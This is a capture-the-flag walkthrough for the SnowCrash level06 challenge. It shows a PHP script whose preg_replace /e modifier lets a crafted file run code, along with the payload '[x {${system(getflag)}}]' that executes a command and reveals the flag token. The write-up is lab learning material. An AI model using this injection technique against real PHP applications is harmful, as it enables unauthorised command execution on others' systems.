__
At first look we have a level06 binary and level06.php
```
#!/usr/bin/php
<?php
function y($m) 
{ 
$m = preg_replace("/\./", " x ", $m); 
$m = preg_replace("/@/", " y", $m); 
return $m; 
}
function x($y, $z) 
{ 
$a = file_get_contents($y);
$a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a); 
$a = preg_replace("/\[/", "(", $a); 
$a = preg_replace("/\]/", ")", $a); 
return $a; 
}
$r = x($argv[1], $argv[2]); 
print $r;
?>
```
__
We take the code annd try to use it on our main machine because I am not really able to place and list directories with the current user on the ssh connection.
After executing with 2 test files as the code takes 2 arguments and is trying to get the contents of the file passed as the first argument we get this interesting message
```
┌──(kali㉿kali)-[~/42/SnowCrash/level06]
└─$ php test.php test test2
PHP Warning:  preg_replace(): The /e modifier is no longer supported, use preg_replace_callback instead in /home/kali/42/SnowCrash/level06/test.php on line 12
```
indicating a possible vulerability using the e Regex Modifier.
__
Looking at the code we can see that it tries to open the file passed as the first argument and looks for patterns of type `[x ...]` so we will try injecting a command into the second part.
```
level06@SnowCrash:~$ echo "[x {\${system(getflag)}}]" > /tmp/malware
level06@SnowCrash:~$ ./level06 /tmp/malware pula
PHP Notice:  Use of undefined constant getflag - assumed 'getflag' in /home/user/level06/level06.php(4) : regexp code on line 1
Check flag.Here is your token : wiok45aaoguiboiki2tuin6ub
PHP Notice:  Undefined variable: Check flag.Here is your token : wiok45aaoguiboiki2tuin6ub in /home/user/level06/level06.php(4) : regexp code on line 1
```


